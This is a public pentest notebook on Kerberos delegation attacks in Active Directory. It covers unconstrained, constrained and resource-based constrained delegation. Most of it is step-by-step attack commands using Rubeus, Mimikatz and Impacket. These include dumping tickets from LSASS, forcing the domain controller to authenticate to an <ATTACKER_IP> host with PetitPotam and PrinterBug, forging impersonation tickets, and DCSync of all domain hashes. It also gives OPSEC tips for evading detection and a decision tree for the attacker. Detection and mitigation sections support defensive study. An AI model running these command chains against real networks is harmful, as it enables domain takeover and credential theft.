# Active Directory Delegation Attacks

Deep-dive into the three Kerberos delegation types in Active Directory: Unconstrained, Constrained, and Resource-Based Constrained Delegation (RBCD). Covers theory, enumeration, exploitation, tools, and defenses.

> **Public notebook:** Use placeholders only. Replace `<DOMAIN>` with the full domain name (for example `<DOMAIN>.<TLD>`). Authorized testing and labs only.

---

## 1. Kerberos Delegation — Core Concepts

### What Is Kerberos Delegation?

Delegation lets a service impersonate a user and access other resources for that user.

- **Example:** a user logs in to a web server. The web server must query SQL Server as that user. Delegation lets the web server use the user's identity to reach SQL.
- **Without delegation:** the web server can only connect to SQL as itself (its machine account).
- **With delegation:** the web server gets the user's ticket and presents it to SQL. SQL sees the request as the user.
- **Risk:** if an attacker compromises a server with delegation, the attacker can impersonate users (including Domain Admins) and reach every service that server trusts.

### Kerberos Ticket Types

| Ticket | Issued by | Purpose | Notes |
|---|---|---|---|
| TGT (Ticket Granting Ticket) | KDC (`AS-REQ` / `AS-REP`) | Proves identity to the KDC | Used to request service tickets; 10 hours by default; most valuable |
| TGS (Ticket Granting Service) | KDC (`TGS-REQ` / `TGS-REP`) | Access to one specific service | Contains the PAC (Privilege Attribute Certificate = group memberships) |

**Forwardable flag:** a TGT or TGS can be marked as forwardable. This lets a delegation service forward the ticket on the user's behalf. This is the core mechanism that delegation abuse uses.

### S4U Extensions

| Extension | Meaning |
|---|---|
| S4U2Self | A service gets a TGS for any user **to itself**. No password or TGT of the target user is needed. It creates an "impersonated" service ticket. |
| S4U2Proxy | A service uses the S4U2Self ticket to get a TGS to **another** service for that user. The S4U2Self ticket must be forwardable. This is how constrained delegation works. |

```text
Attacker (compromised account with delegation)
  → S4U2Self: "Give me a TGS for Administrator TO me"
  → S4U2Proxy: "Use that ticket to get me a TGS to cifs/<DC_HOST>"
  → Present the TGS to <DC_HOST> → access as Administrator
```

---

## 2. Delegation Types — Overview

| Feature | Unconstrained | Constrained | RBCD |
|---|---|---|---|
| Introduced | Windows 2000 | Windows 2003 | Windows 2012 |
| Who controls it | Admin on the service | Admin on the service | Admin on the resource (target) |
| Scope | Any service | Specific SPNs only | Set by the target |
| Ticket stored | Full TGT | No (uses S4U) | No (uses S4U) |
| Requires Domain Admin to set | Yes | Yes | No (just `GenericWrite`) |
| Attack prerequisite | Compromise the server | Compromise the account | Write access on the computer object |
| S4U used | No | S4U2Self + S4U2Proxy | S4U2Self + S4U2Proxy |
| AD attribute | `userAccountControl` flag | `msDS-AllowedToDelegateTo` | `msDS-AllowedToActOnBehalfOfOtherIdentity` |
| Danger level | Critical | High | Critical |

Details:

- **Unconstrained:** the server can impersonate users to any service in the domain. It receives and stores the user's full TGT. Set by `userAccountControl = TRUSTED_FOR_DELEGATION`. `msDS-AllowedToDelegateTo` is not set.
- **Constrained:** the server can impersonate users only to specific SPNs in `msDS-AllowedToDelegateTo`. Uses S4U2Self + S4U2Proxy. Two modes: Kerberos only (needs a forwardable ticket) and Protocol Transition (any auth type can still delegate).
- **RBCD:** the control sits on the target. The target says which accounts can delegate to it. Attribute: `msDS-AllowedToActOnBehalfOfOtherIdentity`. Often attacker-writable.

---

## 3. Unconstrained Delegation

### 3.1 How It Works

```text
User authenticates to a server with unconstrained delegation
  → KDC issues a TGT; user sends the TGT with the forwardable flag
  → Server stores the user's TGT in LSASS memory
  → Server can use that TGT to access any other service as the user
  → TGTs accumulate as users authenticate to the server
```

Attacker view:

- Compromise the machine, dump LSASS, and find TGTs of users who authenticated recently.
- If a Domain Admin authenticated, you have a Domain Admin TGT.
- If no high-privilege user authenticated, coerce a Domain Controller to authenticate to the server (PrinterBug or PetitPotam). The DC sends its TGT. Use it to DCSync.
- Domain Controllers always have unconstrained delegation. Only non-DC machines are interesting.

### 3.2 Enumeration

```powershell
# PowerView (from a Windows foothold)
Get-DomainComputer -Unconstrained | select name, dnshostname, useraccountcontrol
Get-DomainUser -Unconstrained | select samaccountname

# ADSearch (Linux-friendly)
.\ADSearch.exe --search "(&(objectCategory=computer)(userAccountControl:1.2.840.113556.1.4.803:=524288))"

# Filter out Domain Controllers
Get-DomainComputer -Unconstrained | Where-Object {$_.samaccountname -notlike "*DC*"}
```

```bash
# LDAP query from Linux
ldapsearch -H ldap://<DC_IP> -D '<USERNAME>@<DOMAIN>' -w '<PASSWORD>' \
  -b 'DC=<DOMAIN>,DC=<TLD>' \
  '(&(objectCategory=computer)(userAccountControl:1.2.840.113556.1.4.803:=524288))' \
  name dnshostname userAccountControl

# NetExec
nxc ldap <DC_IP> -u '<USERNAME>' -p '<PASSWORD>' --trusted-for-delegation
```

```cypher
// BloodHound query
MATCH (c:Computer {unconstraineddelegation:true}) RETURN c.name
MATCH (u:User {unconstraineddelegation:true}) RETURN u.name
```

### 3.3 Attack Path 1: Dump Existing TGTs

```text
1. Compromise the server with unconstrained delegation (SYSTEM access needed).
2. Dump all Kerberos tickets from LSASS.
3. Find high-value TGTs (look for krbtgt, Administrator, Domain Admin accounts).
4. Import the TGT.
5. Access resources as the impersonated user.
```

```powershell
# Step 2: dump all tickets
.\Rubeus.exe dump /nowrap
.\Rubeus.exe dump /service:krbtgt /nowrap
```

```text
# Mimikatz
sekurlsa::tickets /export
sekurlsa::logonpasswords
```

```powershell
# Step 4: import the TGT
.\Rubeus.exe ptt /ticket:<BASE64_TICKET>

# Verify
klist
```

```text
# Mimikatz: import from an exported .kirbi file
kerberos::ptt C:\path\to\ticket.kirbi
```

```cmd
dir \\<DC_HOST>\C$
.\PsExec.exe \\<DC_HOST> cmd.exe
```

### 3.4 Attack Path 2: Coerce DC Authentication (PrinterBug / PetitPotam)

```text
Scenario: no high-privilege user authenticated yet.
  → Force the DC to authenticate to your server.
  → The DC sends its TGT.
  → You get the DC machine account TGT, then DCSync.
```

```powershell
# Step 1: on the compromised server, watch for new TGTs
.\Rubeus.exe monitor /interval:5 /nowrap
```

```bash
# Step 2: trigger coerced authentication from the DC to the compromised server

# Method A: PrinterBug (MS-RPRN, needs a domain user)
printerbug.py '<DOMAIN>/<USERNAME>:<PASSWORD>'@<DC_IP> <ATTACKER_IP>

# Method B: PetitPotam (MS-EFSRPC, sometimes works unauthenticated)
impacket-PetitPotam -u '<USERNAME>' -p '<PASSWORD>' -d <DOMAIN> <ATTACKER_IP> <DC_IP>
impacket-PetitPotam <ATTACKER_IP> <DC_IP>

# Method C: Coercer (tries all coercion methods)
Coercer coerce -t <DC_IP> -l <ATTACKER_IP> -u '<USERNAME>' -p '<PASSWORD>' -d <DOMAIN>
```

```powershell
# SpoolSample (Windows)
.\SpoolSample.exe <DC_IP> <ATTACKER_IP>
```

```text
# Step 3: catch the DC machine account TGT in the Rubeus monitor output
Look for: ServiceName: krbtgt | UserName: <DC_HOST>$ (DC machine account)
```

```powershell
# Step 4: import the DC machine account TGT
.\Rubeus.exe ptt /ticket:<DC_TGT_BASE64>
```

```text
# Step 5: DCSync as the DC machine account (Mimikatz)
lsadump::dcsync /user:krbtgt /domain:<DOMAIN>
lsadump::dcsync /all /csv
```

```bash
# Or with Impacket from Linux
impacket-getST -spn 'cifs/<DC_FQDN>' -impersonate 'Administrator' \
  -hashes :<NT_HASH> '<DOMAIN>/<DC_HOST>$'
impacket-secretsdump -k -no-pass <DC_FQDN>
```

### Unconstrained Delegation Attack from Linux

```bash
# Step 1: krbrelayx setup on the attacker machine
pip3 install krbrelayx
krbrelayx.py --krbsalt '<DOMAIN>.<USERNAME>' --krbpass '<MACHINE_PASSWORD>'
```

```bash
# Step 2: coerce (PrinterBug from Linux)
printerbug.py '<DOMAIN>/<USERNAME>:<PASSWORD>'@<DC_IP> <ATTACKER_IP>
```

```text
Step 3: krbrelayx catches the TGT and saves it as a .ccache file.
```

```bash
# Step 4: use the .ccache
export KRB5CCNAME=<TICKET_FILE>.ccache
impacket-secretsdump -k -no-pass -dc-ip <DC_IP> '<DOMAIN>/<DC_HOST>$'@<DC_IP>
```

---

## 4. Constrained Delegation

### 4.1 How It Works

```text
Admin configures: "WebServer can impersonate users only to mssql/<SQL_HOST>"
  → msDS-AllowedToDelegateTo = mssql/<SQL_HOST>
```

Attack flow (after the service account is compromised):

1. You have the account's hash or password.
2. S4U2Self: request a TGS for `Administrator` to the service itself. The KDC issues a forwardable TGS. No Administrator credentials are needed.
3. S4U2Proxy: use that TGS to get a TGS for `Administrator` to the target SPN.
4. Present the TGS to the target service and access it as `Administrator`.

Key points:

- You can impersonate any user (including Domain Admin) to the target service.
- Protected Users may block delegation. Disabled users sometimes still work.
- Protocol Transition mode does not need Kerberos auth from the victim first.
- You can reach only the SPNs in `msDS-AllowedToDelegateTo`.
- `cifs/<TARGET_HOST>` gives file system access. `host/<TARGET_HOST>` gives WMI and remote execution. `ldap/<DC_HOST>` allows DCSync.

### 4.2 Enumeration

```powershell
# PowerView
Get-DomainUser -TrustedToAuth | select samaccountname, msds-allowedtodelegateto
Get-DomainComputer -TrustedToAuth | select name, msds-allowedtodelegateto

# Find accounts with Protocol Transition (TRUSTED_TO_AUTH_FOR_DELEGATION, 0x1000000)
Get-DomainUser | Where-Object {$_.useraccountcontrol -band 0x1000000}
```

```bash
# LDAP query
ldapsearch -H ldap://<DC_IP> -D '<USERNAME>@<DOMAIN>' -w '<PASSWORD>' \
  -b 'DC=<DOMAIN>,DC=<TLD>' \
  '(msDS-AllowedToDelegateTo=*)' \
  sAMAccountName msDS-AllowedToDelegateTo userAccountControl

# NetExec
nxc ldap <DC_IP> -u '<USERNAME>' -p '<PASSWORD>' -M find-delegation
```

```cypher
// BloodHound
MATCH (u:User) WHERE u.allowedtodelegate IS NOT NULL RETURN u.name, u.allowedtodelegate
MATCH (c:Computer) WHERE c.allowedtodelegate IS NOT NULL RETURN c.name, c.allowedtodelegate
```

Attack surface from `msDS-AllowedToDelegateTo`:

| SPN | Access |
|---|---|
| `cifs/<TARGET_HOST>` | Read/write file system, PsExec → SYSTEM |
| `http/<TARGET_HOST>` | Web service impersonation |
| `ldap/<DC_HOST>` | DCSync rights |
| `host/<TARGET_HOST>` | WMI execution |
| `mssql/<TARGET_HOST>` | Database access as any user |
| `krbtgt/<DOMAIN>` | Equivalent to a Golden Ticket |

### 4.3 Exploitation — Rubeus (Windows)

```powershell
# Step 1: get a TGT for the service account
# With password
.\Rubeus.exe asktgt /user:<SERVICE_ACCOUNT> /password:'<PASSWORD>' \
  /domain:<DOMAIN> /dc:<DC_IP> /nowrap

# With NTLM hash
.\Rubeus.exe asktgt /user:<SERVICE_ACCOUNT> /rc4:<NT_HASH> \
  /domain:<DOMAIN> /dc:<DC_IP> /nowrap

# Step 2: S4U attack — impersonate Administrator to cifs/<TARGET_HOST>
.\Rubeus.exe s4u /ticket:<TGT_BASE64> \
  /impersonateuser:Administrator \
  /msdsspn:cifs/<TARGET_FQDN> \
  /ptt

# Step 3: verify and access
klist
dir \\<TARGET_COMPUTER>\C$
```

```cmd
.\PsExec.exe \\<TARGET_COMPUTER> cmd.exe
```

```powershell
# Step 4 (optional): get host/ as well (alt service trick)
.\Rubeus.exe s4u /ticket:<TGT_BASE64> \
  /impersonateuser:Administrator \
  /msdsspn:cifs/<TARGET_FQDN> \
  /altservice:host \
  /ptt
```

The KDC validates the server part of the SPN, not the service. A delegation to `cifs/` can request `altservice:host` for free.

### 4.3 Exploitation — Impacket (Linux)

```bash
# With password
impacket-getST -spn 'cifs/<TARGET_FQDN>' \
  -impersonate 'Administrator' \
  '<DOMAIN>/<SERVICE_ACCOUNT>:<PASSWORD>' \
  -dc-ip <DC_IP>

# With hash
impacket-getST -spn 'cifs/<TARGET_FQDN>' \
  -impersonate 'Administrator' \
  -hashes :<NT_HASH> \
  '<DOMAIN>/<SERVICE_ACCOUNT>' \
  -dc-ip <DC_IP>
# Output: Administrator.ccache
```

```bash
export KRB5CCNAME=./Administrator.ccache

impacket-smbclient -k -no-pass '<DOMAIN>/Administrator@<TARGET_FQDN>'
impacket-secretsdump -k -no-pass <TARGET_FQDN>
impacket-psexec -k -no-pass <TARGET_FQDN>
```

### Delegation to ldap/<DC_HOST> → DCSync

```bash
impacket-getST -spn 'ldap/<DC_FQDN>' \
  -impersonate 'Administrator' \
  '<DOMAIN>/<SERVICE_ACCOUNT>:<PASSWORD>' \
  -dc-ip <DC_IP>

export KRB5CCNAME=./Administrator.ccache
impacket-secretsdump -k -no-pass -just-dc <DC_FQDN>
```

### Constrained Delegation with Protocol Transition

Protocol Transition means `TRUSTED_TO_AUTH_FOR_DELEGATION` is set. S4U2Self works with any authentication type, so no Kerberos auth is needed from the victim. The attack commands are the same; `impacket-getST` handles it.

```powershell
Get-DomainUser <SERVICE_ACCOUNT> | select useraccountcontrol
```

---

## 5. Resource-Based Constrained Delegation (RBCD)

### 5.1 How It Works

- Traditional delegation: the source says "I can delegate TO these targets".
- RBCD: the target says "These sources are allowed to delegate TO ME".
- Attribute on the target computer: `msDS-AllowedToActOnBehalfOfOtherIdentity`. It holds the SID of each account allowed to delegate to this computer.
- Any account with `GenericWrite` or `GenericAll` on the target computer object can set it. Domain Admin is not needed.

Common ways to get RBCD:

1. `GenericWrite` or `GenericAll` on the target computer object
2. `WriteProperty` on the target computer
3. `WriteDACL` on the target computer (change the ACL first)
4. Ownership of the target computer object
5. SYSTEM on any machine in the domain (write RBCD on itself)
6. Machine Account Quota (MAQ) above 0 (default is 10): create a computer account

RBCD requirements:

1. An account you control with an SPN. Machine accounts always have SPNs. Service accounts may have SPNs. With MAQ above 0, you can create a machine account.
2. Write access on the target computer's AD object.

```text
Attacker controls <FAKE_COMPUTER>$; has GenericWrite on <TARGET_COMPUTER>
  → Set <TARGET_COMPUTER>'s msDS-AllowedToActOnBehalfOfOtherIdentity to <FAKE_COMPUTER>$
  → S4U2Self: <FAKE_COMPUTER>$ requests a TGS for Administrator to <FAKE_COMPUTER>$
  → S4U2Proxy: <FAKE_COMPUTER>$ requests a TGS for Administrator to cifs/<TARGET_COMPUTER>
  → Present the TGS → SYSTEM on <TARGET_COMPUTER>
```

### 5.2 Enumeration

```powershell
# Find computers with the RBCD attribute set
Get-DomainComputer | Where-Object {$_.'msds-allowedtoactonbehalfofotheridentity' -ne $null} | \
  select name, 'msds-allowedtoactonbehalfofotheridentity'

# Find accounts with write access on a computer object
Get-DomainObjectAcl -Identity <TARGET_COMPUTER> -ResolveGUIDs | \
  Where-Object {$_.ActiveDirectoryRights -match "WriteProperty|GenericWrite|GenericAll|WriteDacl"} | \
  select SecurityIdentifier, ActiveDirectoryRights

# Translate a SID to a name
Convert-SidToName <SID>

# Check if your current user has write access on any computer
$currentSID = (Get-DomainUser $env:USERNAME).objectsid
Get-DomainObjectAcl -LDAPFilter "(objectClass=computer)" -ResolveGUIDs | \
  Where-Object {$_.SecurityIdentifier -eq $currentSID -and
                $_.ActiveDirectoryRights -match "WriteProperty|GenericWrite|GenericAll"}

# Check Machine Account Quota (MAQ)
Get-DomainObject -Identity "DC=<DOMAIN>,DC=<TLD>" -Properties ms-DS-MachineAccountQuota
```

```bash
# LDAP from Linux: computers with RBCD set
ldapsearch -H ldap://<DC_IP> -D '<USERNAME>@<DOMAIN>' -w '<PASSWORD>' \
  -b 'DC=<DOMAIN>,DC=<TLD>' \
  '(msDS-AllowedToActOnBehalfOfOtherIdentity=*)' \
  sAMAccountName msDS-AllowedToActOnBehalfOfOtherIdentity

# Check MAQ
ldapsearch -H ldap://<DC_IP> -D '<USERNAME>@<DOMAIN>' -w '<PASSWORD>' \
  -b 'DC=<DOMAIN>,DC=<TLD>' '(objectClass=domain)' ms-DS-MachineAccountQuota
```

> If MAQ is above 0, any domain user can create machine accounts, so RBCD is possible. BloodHound is the best tool for finding paths. Look for `GenericWrite`, `GenericAll`, and `WriteDacl` edges to computer objects.

### 5.3 Exploitation — Windows (PowerView + Rubeus)

```powershell
# Step 1: create a fake machine account
. .\Powermad.ps1
New-MachineAccount -MachineAccount '<FAKE_COMPUTER>$' `
  -Password $(ConvertTo-SecureString '<PASSWORD>' -AsPlainText -Force)
Get-DomainComputer '<FAKE_COMPUTER>$' | select name, objectsid
$FakeSID = (Get-DomainComputer '<FAKE_COMPUTER>$').objectsid

# Step 2: set RBCD on the target computer (needs GenericWrite)
$SD = New-Object Security.AccessControl.RawSecurityDescriptor `
  -ArgumentList "O:BAD:(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;$FakeSID)"
$SDBytes = New-Object byte[] ($SD.BinaryLength)
$SD.GetBinaryForm($SDBytes, 0)

Get-DomainComputer <TARGET_COMPUTER> | Set-DomainObject `
  -Set @{'msds-allowedtoactonbehalfofotheridentity'=$SDBytes}
Get-DomainComputer <TARGET_COMPUTER> | select 'msds-allowedtoactonbehalfofotheridentity'

# Step 3: get a TGT for the fake machine account
.\Rubeus.exe asktgt /user:'<FAKE_COMPUTER>$' /password:'<PASSWORD>' `
  /domain:<DOMAIN> /dc:<DC_IP> /nowrap

# Step 4: S4U2Self + S4U2Proxy — impersonate Administrator on the target
.\Rubeus.exe s4u /ticket:<FAKE_TGT_BASE64> `
  /impersonateuser:Administrator `
  /msdsspn:cifs/<TARGET_FQDN> `
  /ptt

# Step 5: access the target
klist
dir \\<TARGET_COMPUTER>\C$
```

```cmd
.\PsExec.exe \\<TARGET_COMPUTER> cmd.exe
```

### 5.3 Exploitation — Linux (Impacket)

```bash
# Step 1: create a fake machine account
impacket-addcomputer -computer-name '<FAKE_COMPUTER>$' -computer-pass '<PASSWORD>' \
  -dc-ip <DC_IP> '<DOMAIN>/<USERNAME>:<PASSWORD>'

# Step 2: set the RBCD attribute on the target
impacket-rbcd -f '<FAKE_COMPUTER>$' -t <TARGET_COMPUTER> -dc-ip <DC_IP> \
  -action write '<DOMAIN>/<USERNAME>:<PASSWORD>'

# Verify
impacket-rbcd -t <TARGET_COMPUTER> -dc-ip <DC_IP> \
  -action read '<DOMAIN>/<USERNAME>:<PASSWORD>'
```

```bash
# Step 3: get a TGT for the fake machine account
impacket-getTGT -dc-ip <DC_IP> '<DOMAIN>/<FAKE_COMPUTER>$:<PASSWORD>'
export KRB5CCNAME=./'<FAKE_COMPUTER>$'.ccache

# Step 4: S4U full chain — ticket for Administrator on the target
impacket-getST -spn 'cifs/<TARGET_FQDN>' \
  -impersonate 'Administrator' \
  -dc-ip <DC_IP> \
  '<DOMAIN>/<FAKE_COMPUTER>$:<PASSWORD>'
export KRB5CCNAME=./Administrator.ccache

# Step 5: remote access as Administrator
impacket-psexec -k -no-pass <TARGET_FQDN>
impacket-wmiexec -k -no-pass <TARGET_FQDN>
impacket-smbclient -k -no-pass <TARGET_FQDN>
impacket-secretsdump -k -no-pass <TARGET_FQDN>
```

### RBCD on a Domain Controller (Full Domain Compromise)

If you have `GenericWrite` on the DC computer object, set RBCD and delegate to the DC. Then impersonate a Domain Admin and DCSync.

```bash
impacket-rbcd -f '<FAKE_COMPUTER>$' -t <DC_HOST> -dc-ip <DC_IP> \
  -action write '<DOMAIN>/<USERNAME>:<PASSWORD>'

impacket-getST -spn 'cifs/<DC_FQDN>' \
  -impersonate 'Administrator' \
  -dc-ip <DC_IP> \
  '<DOMAIN>/<FAKE_COMPUTER>$:<PASSWORD>'

export KRB5CCNAME=./Administrator.ccache
impacket-secretsdump -k -no-pass <DC_FQDN>
```

### Cleanup

```bash
# Remove the RBCD attribute
impacket-rbcd -f '<FAKE_COMPUTER>$' -t <TARGET_COMPUTER> -dc-ip <DC_IP> \
  -action remove '<DOMAIN>/<USERNAME>:<PASSWORD>'

# Delete the fake machine account
impacket-addcomputer -computer-name '<FAKE_COMPUTER>$' \
  -dc-ip <DC_IP> -action delete '<DOMAIN>/<USERNAME>:<PASSWORD>'
```

```powershell
# Windows cleanup
Set-DomainObject -Identity <TARGET_COMPUTER> `
  -Clear 'msds-allowedtoactonbehalfofotheridentity'
```

---

## 6. Machine Account Quota (MAQ) + RBCD Chain

By default, `ms-DS-MachineAccountQuota = 10`. Any domain user can create up to 10 computer accounts. Computer accounts always have SPNs. Create a fake computer account and use it for RBCD.

Requirements: a domain user, `GenericWrite` on any computer, MAQ above 0.

```powershell
# Check MAQ
(Get-DomainObject -Identity "DC=<DOMAIN>,DC=<TLD>").'ms-DS-MachineAccountQuota'

# Count how many machines the current user already created
Get-DomainComputer -LDAPFilter "(ms-DS-CreatorSID=<USER_SID>)"
```

```bash
# One-command automated chain from Linux
# Step 1: create a machine account
impacket-addcomputer -computer-name '<FAKE_COMPUTER>$' -computer-pass '<PASSWORD>' \
  -dc-ip <DC_IP> '<DOMAIN>/<USERNAME>:<PASSWORD>'

# Step 2: set RBCD
impacket-rbcd -f '<FAKE_COMPUTER>$' -t <TARGET_COMPUTER> -action write \
  -dc-ip <DC_IP> '<DOMAIN>/<USERNAME>:<PASSWORD>'

# Step 3: get a service ticket (S4U chain)
impacket-getST -spn 'cifs/<TARGET_FQDN>' \
  -impersonate 'Administrator' \
  -dc-ip <DC_IP> '<DOMAIN>/<FAKE_COMPUTER>$:<PASSWORD>'

# Step 4: use the ticket
export KRB5CCNAME=./Administrator.ccache
impacket-psexec -k -no-pass <TARGET_FQDN>
```

OPSEC:

- Creating a machine account logs Security event `4741`.
- Use a realistic machine account name.
- Use a random password.
- Clean up the machine account soon after the attack.
- Alternatively, use an existing compromised machine account. It creates less noise.

---

## 7. Delegation Enumeration Master Reference

### PowerView — Full Delegation Audit

```powershell
Import-Module .\PowerView.ps1

Write-Host "=== UNCONSTRAINED DELEGATION (Computers) ===" -ForegroundColor Red
Get-DomainComputer -Unconstrained -Properties name,dnshostname,useraccountcontrol |
  Where-Object {$_.samaccountname -notlike "*DC*"} | Format-Table

Write-Host "=== UNCONSTRAINED DELEGATION (Users) ===" -ForegroundColor Red
Get-DomainUser -Unconstrained -Properties samaccountname,useraccountcontrol | Format-Table

Write-Host "=== CONSTRAINED DELEGATION (Users) ===" -ForegroundColor Yellow
Get-DomainUser -TrustedToAuth -Properties samaccountname,'msds-allowedtodelegateto' |
  Format-Table

Write-Host "=== CONSTRAINED DELEGATION (Computers) ===" -ForegroundColor Yellow
Get-DomainComputer -TrustedToAuth -Properties name,'msds-allowedtodelegateto' |
  Format-Table

Write-Host "=== RBCD (Computers with attribute set) ===" -ForegroundColor Cyan
Get-DomainComputer -Properties name,'msds-allowedtoactonbehalfofotheridentity' |
  Where-Object {$_.'msds-allowedtoactonbehalfofotheridentity' -ne $null} | Format-Table

Write-Host "=== MACHINE ACCOUNT QUOTA ===" -ForegroundColor Green
(Get-DomainObject -Identity "DC=<DOMAIN>,DC=<TLD>").'ms-DS-MachineAccountQuota'
```

```bash
# Impacket: one command for all delegation types
impacket-findDelegation '<DOMAIN>/<USERNAME>:<PASSWORD>' -dc-ip <DC_IP>
# Output: Account Name | Account Type | Delegation Type | Delegation To

# NetExec
nxc ldap <DC_IP> -u '<USERNAME>' -p '<PASSWORD>' --trusted-for-delegation
nxc ldap <DC_IP> -u '<USERNAME>' -p '<PASSWORD>' -M find-delegation
nxc ldap <DC_IP> -u '<USERNAME>' -p '<PASSWORD>' --kdcHost <DC_IP> -M maq
```

### BloodHound Queries

```cypher
// Unconstrained delegation computers (not DCs)
MATCH (c:Computer {unconstraineddelegation:true})
WHERE NOT c.name CONTAINS "DC"
RETURN c.name

// Constrained delegation paths
MATCH (n) WHERE n.allowedtodelegate IS NOT NULL
RETURN n.name, n.allowedtodelegate

// RBCD opportunities (who has write access on computers)
MATCH p=(u)-[:GenericWrite|GenericAll|WriteDacl|WriteOwner]->(c:Computer)
RETURN p

// Path from an owned user to Domain Admins via delegation
MATCH p=shortestPath((u:User {owned:true})-[*1..]->(g:Group {name:"DOMAIN ADMINS@<DOMAIN_UPN>"}))
WHERE ANY(r IN relationships(p) WHERE type(r) IN ['AllowedToDelegate','AllowedToAct'])
RETURN p
```

---

## 8. BloodHound — Finding Delegation Paths

| Edge | Meaning |
|---|---|
| `AllowedToDelegate` | Constrained delegation (account → SPN) |
| `AllowedToAct` | RBCD (who can delegate to the computer) |
| `GenericWrite` | Can set RBCD on this computer |
| `GenericAll` | Full control, so can set RBCD |
| `WriteDACL` | Give yourself `GenericWrite`, then RBCD |
| `WriteOwner` | Take ownership, then `WriteDACL`, then `GenericWrite`, then RBCD |

Workflow:

1. Import BloodHound data (`bloodhound-python -c all`).
2. Mark compromised accounts as Owned.
3. Open **Analysis → Shortest Paths to Domain Admins**.
4. Look for delegation edges.
5. Right-click an edge → **Help** for example commands.

```cypher
// All unconstrained delegation non-DC computers
MATCH (c:Computer {unconstraineddelegation:true})
WHERE NOT c.name STARTS WITH "DC"
RETURN c.name, c.operatingsystem

// All constrained delegation paths
MATCH p=(a)-[:AllowedToDelegate]->(b)
RETURN a.name, b.name

// RBCD opportunities from owned accounts
MATCH p=(u:User {owned:true})-[:GenericWrite|GenericAll]->(c:Computer)
RETURN u.name, c.name

// Full RBCD chain to a target
MATCH p=(u:User {owned:true})-[:GenericWrite|GenericAll]->(c:Computer)-[:AllowedToAct]->(target)
RETURN p

// Computers that can delegate to a DC
MATCH (c:Computer)-[:AllowedToDelegate]->(t)
WHERE t.name CONTAINS "DC"
RETURN c.name, t.name

// Shortest delegation paths from owned nodes to high-value targets
MATCH p=shortestPath((owned {owned:true})-[*1..5]->(hvt:Computer))
WHERE ANY(r IN relationships(p) WHERE type(r) IN ['AllowedToDelegate','AllowedToAct','GenericWrite'])
RETURN p LIMIT 10
```

---

## 9. Detection & Defense

### Detection

| Technique | Event ID | Indicator |
|---|---|---|
| Unconstrained | 4769 | Service ticket request with the forwardable flag (`0x40810010`) from a non-DC server |
| Unconstrained | 4742 | Computer account changed; `TRUSTED_FOR_DELEGATION` flag added to UAC |
| Unconstrained | 4624 | High-privilege accounts logging in to non-DC servers |
| Unconstrained | RPC monitoring | Coercion attempts (`MS-RPRN`, `MS-EFSRPC`) from external IPs |
| Constrained | 4769 | TGS request with S4U2Self or S4U2Proxy for a privileged user by a service account |
| Constrained | 4648 | Explicit credential logon using a delegated ticket |
| RBCD | 4662 | Object operation on a computer object |
| RBCD | 4741 | New computer account created (MAQ abuse) |
| RBCD | 5136 | Directory object modified: `msDS-AllowedToActOnBehalfOfOtherIdentity` changed |

Alert on any change to `msDS-AllowedToActOnBehalfOfOtherIdentity`.

### Mitigations

Against unconstrained delegation:

- Do not configure unconstrained delegation on non-DC machines.
- Add privileged accounts (Domain Admin, Enterprise Admin, Schema Admin) to **Protected Users**.
- Set "Account is sensitive and cannot be delegated" on all privileged accounts.
- Disable the Print Spooler service on DCs.
- Block `MS-EFSRPC` at the firewall.
- Monitor which accounts authenticate to servers with unconstrained delegation.

Against constrained delegation:

- Audit `msDS-AllowedToDelegateTo`. Keep only the SPNs that are needed.
- Do not allow delegation to `ldap/<DC_HOST>`.
- Prefer Kerberos-only mode (Protocol Transition off).
- Add service accounts to Protected Users where possible.

Against RBCD:

- Set `ms-DS-MachineAccountQuota = 0`.

```powershell
Set-ADDomain -Identity <DOMAIN> -Replace @{'ms-DS-MachineAccountQuota'=0}
```

- Audit and reduce `GenericWrite` and `GenericAll` ACLs on computer objects.
- Monitor Event ID `5136` for changes to `msDS-AllowedToActOnBehalfOfOtherIdentity`.
- Audit RBCD settings regularly.

```powershell
Get-ADComputer -Filter * -Properties msDS-AllowedToActOnBehalfOfOtherIdentity |
  Where-Object {$_.'msDS-AllowedToActOnBehalfOfOtherIdentity' -ne $null}
```

**Protected Users group:** adding an account to Protected Users enforces:

- No Kerberos delegation (the account cannot be delegated).
- No NTLM authentication.
- 4-hour Kerberos ticket lifetime (not 10 hours).
- No DES or RC4; AES only.
- No credential caching.

Add all admin and privileged accounts to Protected Users.

---

## 10. Decision Tree — Which Attack to Use

```text
START: You have some access to the domain.
First: run impacket-findDelegation, PowerView, and BloodHound.
```

**Q1: Is any non-DC computer set to unconstrained delegation?**

- YES → Do you have SYSTEM on that computer?
  - YES → Dump tickets (`Rubeus dump`).
    - Domain Admin TGT found → use it.
    - No Domain Admin TGT → coerce DC auth (PrinterBug, PetitPotam, Coercer) → catch DC TGT → DCSync.
  - NO → Try to compromise that computer first. It is a high-value target.
- NO → Go to Q2.

**Q2: Does any account have constrained delegation?**

- YES → Do you have the account's password or hash?
  - YES → What SPN can it delegate to?
    - `cifs/<TARGET_HOST>` → file system and PsExec → SYSTEM
    - `ldap/<DC_HOST>` → DCSync → all hashes
    - `host/<TARGET_HOST>` → WMI exec → SYSTEM
    - `mssql/<TARGET_HOST>` → database access as any user
    - Run `impacket-getST -spn <SPN> -impersonate Administrator`.
  - NO → Note it and keep enumerating.
- NO → Go to Q3.

**Q3: Do you have `GenericWrite`, `GenericAll`, or `WriteDACL` on any computer?**

- YES → RBCD attack.
  - Do you control an account with an SPN?
    - YES → Set RBCD → S4U chain → SYSTEM on the target.
    - NO → Is MAQ above 0?
      - YES → Create a machine account → set RBCD → S4U → SYSTEM.
      - NO → Find another account with an SPN (check service accounts).
- NO → Go to Q4.

**Q4: Do you have any domain user account and MAQ above 0?**

- YES → Do you have `GenericWrite` on any computer?
  - YES → Create `<FAKE_COMPUTER>$` → RBCD → SYSTEM on the target.
  - NO → Enumerate ACLs more carefully. Use BloodHound.
- NO → Go to Q5.

**Q5: Do you have SYSTEM on any domain machine?**

- YES → Set RBCD on that machine. SYSTEM has write access on itself. Create `<FAKE_COMPUTER>$`, set RBCD on the current machine, get a ticket, and dump LSASS for more credentials. Repeat.
- NO TO ALL → Keep enumerating:
  - BloodHound ACL paths (`WriteDACL`, `WriteOwner`, `GenericWrite`)
  - Kerberoasting (service accounts often have delegation)
  - Passwords in AD descriptions, then re-run this tree
  - Password spraying, then re-run this tree

### Quick Command Reference

```powershell
# Unconstrained: monitor and catch a coerced DC TGT
.\Rubeus.exe monitor /interval:5 /nowrap
.\Rubeus.exe ptt /ticket:<DC_TGT_BASE64>
